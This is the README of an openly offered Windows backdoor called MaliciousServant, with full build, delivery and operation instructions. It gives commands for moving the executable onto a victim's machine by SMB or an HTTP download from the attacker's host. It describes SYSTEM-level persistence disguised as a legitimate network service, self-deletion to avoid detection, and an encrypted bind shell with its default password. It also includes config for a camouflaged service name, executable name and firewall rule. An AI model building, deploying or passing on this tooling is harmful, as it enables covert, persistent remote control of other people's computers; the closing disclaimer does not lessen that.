# 🩸 **Malicious Servant** 🩸
<p align="center">
<img src="contents/Alucard.gif"
	alt="MaliciousServant"
	width="600"
	style="float: left; margin-right: 10px;" />
</p>

MaliciousServant is a windows backdoor that automatically creates persistence upon execution, by copying itself to **C:\WIndows\System32** and creating its own windows service, camouflaging itself as a legit windows service executable.  
As a windows service, it will be executed by NT-AUTHORITY/system, which means, every action/command executed will be done as system. MaliciousServant's communications are also encrypted, which means it doesnt matter if theres network packet monitoring on the network, it wont be possible to get the plaintext tcp stream.

# Creating a MaliciousServant executable 🛠️
## 1.
First we will need to copy the respository to our local machine.
```bash
git clone https://github.com/kayl22/MaliciousServant
cd ./MaliciousServant
```
## 2.
Then, we need to create the openssl cert and key to configure the tls layer on the tcp connection. There is a **GenCert.sh** bash script in this repository that automates the whole process, just execute it and press ENTER on all the openssl inputs.
```bash
bash ./GenCert.sh
```
This will create the **server.key** and **server.crt** files, just copy their content and paste it in **./src/certFiles.go**, on **certKey** and **certContent** variables values respectively.
```go
var certKey string =`-----BEGIN PRIVATE KEY-----
MIIEvgIBADANBgkqhkiG9w..................AgEAAoIBAQC/cgDaWYpxA0r6
FB5baVwZrZiAINHBVoBYUDHB
-----END PRIVATE KEY-----`

var certContent string =`-----BEGIN CERTIFICATE-----
rYY4p1............................................tsh0BMGvIH23qH
v8wuuQmrF2iEBweFuNMD
-----END CERTIFICATE-----`
```
**[!] KEEP IN MIND THIS PART IS EXTREMELY IMPORTANT**  
If you dont do this correctly, when attempting to open a socket, your MaliciousServant executable will fail. We can also easily customize MaliciousServant's bind port, service name, camouflage executable name... by just changing it in **./src/main.go** on the global variables part. To see how to do it in depth go to the end of this document.
## 3.
Now, we will just have to compile the binary, you can do it manually, or if you prefer, you can use the makefile from this repo.
```bash
make install
```
This will create a MaliciousServant.exe file on the cloned respository directory.
## 4.
After creating the executable, we now just have to pass it to the windows victim's machine, as always, we could pass it through an smb or http server.
```bash
# On the attacker machine
impacket-smbserver normal_share $(pwd) -smb2support

# On victim's machine
copy \\<attacker-ip>\normal_share\<name>.exe <name>.exe
```
```bash
# On the attacker machine
sudo python3 -m http.server 80

# On victim's machine
powershell /c iwr -Uri http://<attacker-ip>/<name>.exe -OutFile ./<name>.exe
```
## 5.
The installation is pretty simple, when a user, tries executing the program, MaliciousServant will prompt for Administrator privileges, if the privileged user press Accept, MaliciousServant will be able to make the whole persistence creation process, which is basically copying itself to **C:\Windows\System32**, adopting a new svc like filename to camouflage and also creating a new windows service that will execute MaliciousServant as system on each system reboot. After finishing the whole persistence creation process, MaliciousServant will automatically remove itself to avoid getting caught.

# How to connect to it 🔌
Once MaliciousServant is successfully installed on a windows machine, it will open a socket and listen for incoming connections, to connect to MaliciousServant you will need a socket client that supports tls encryption, in this example we will be using openssl.
```bash
openssl s_client -connect <victims-ip>:<port>
```
This will create an encrypted connection with MaliciousServant's listener, but we wont receive any output, thats because MaliciousServant needs a password in order to let clients access the control panel. The default password is "623fa6a7a9f41b3ecb5cc245a8f16469", but you can change it on the global variables at **./src/main.go**.
<p align="center">
<img src="contents/MaliciousServantInterface.png"
	alt="Connection"
	width="600"
	style="float: left; margin-right: 10px;" />
</p>

After typing the correct password, MaliciousServant will let us access its control panel, from there, we will be able to get a cmd shell or remove persistence from the system. This is the list of MaliciousServant's control panel commands.
```javascript
 +-+-+ +-+-+-+-+ +-+-+-+-+-+
 |M S| |H e l p| |P a n e l|
 +-+-+ +-+-+-+-+ +-+-+-+-+-+
+-----------------------------------------------------------------------+
|Commands:	                                							|
|									                                    |
| help		| Print this help panel					                    |
| sysinfo	| Get system info					                        |
| shell		| Spawn a cmd						                        |
| exit		| Close tcp connection					                    |
| remove	| Remove all persistence from the infected machine	        |
+-----------------------------------------------------------------------+
```
# removing persistence 🧹
From MaliciousServant's control panel, we will be able to remotely remove persistence from the machine, if we type "remove", we will enter the persistence removal panel, where we will be asked if we really want to remove persistence, if "Y" is typed, the whole removal process will start.
<p align="center">
<img src="contents/PersistenceRemoval.png"
	alt="Removal"
	width="600"
	style="float: left; margin-right: 10px;" />
</p>

## How does it work
To remove persistence, first, It removes the MaliciousServant's windows service and then it creates a process using the windows api to remove our camouflaged executable.

# Customizing MaliciousServant 📐
We can easily customize MaliciousServant's behavior by changing the **./src/main.go** global variables values.
```go
/* BINDSHELL CONFIG */

var port string = "2222"

//////////////////////

/* SERVICE CONFIG */

var svcName string = "WinNetManager"                                                // Windows Service Name
var svcDesc string = "Windows Official Network Processes Manager"                   // Windows Service Description
var svcDisplay string = "Windows Network Manager"                                   // Windows Service Display Name
var svcPasswd string = "623fa6a7a9f41b3ecb5cc245a8f16469"                           // MaliciousServant's Password

var exeName string = "netsvc.exe"                                                   // Camouflaged Executable Name
var exePath string = os.Getenv("WINDIR")+"\\System32\\"+exeName                     // Camouflaged Executable Path

////////////////////

/* FIREWALL RULES CONFIG */

var ruleName string = "NetManager"                                                  // Windows Firewall Inbound/Outbound Rule Name

///////////////////////////
```
# Final Thougths
All in all, MaliciousServant is a little piece of malware that covers the whole process of creating and removing persistence on a windows machine, by creating a rogue windows service that will open a backdoor to let attackers control the machine remotely. Its simplicity on the one-click persistence creation process serves as a proof of concept of how malware could behave and infect a whole machine by just being executed by a privileged user. MaliciousServant isnt meant to be the typical flashy skid malware/tool, but a simple and reliable windows backdoor.

# Disclaimer ⚠️
Im not responsible for any unethical use given to this tool, this project was created as an offensive cybersecurity exercise to explore ways of creating persistence on windows systems and getting privileged remote control over them. By using this tool you ackwnoledge that you alone are fully responsible for any malicious activity or any damage created using it.
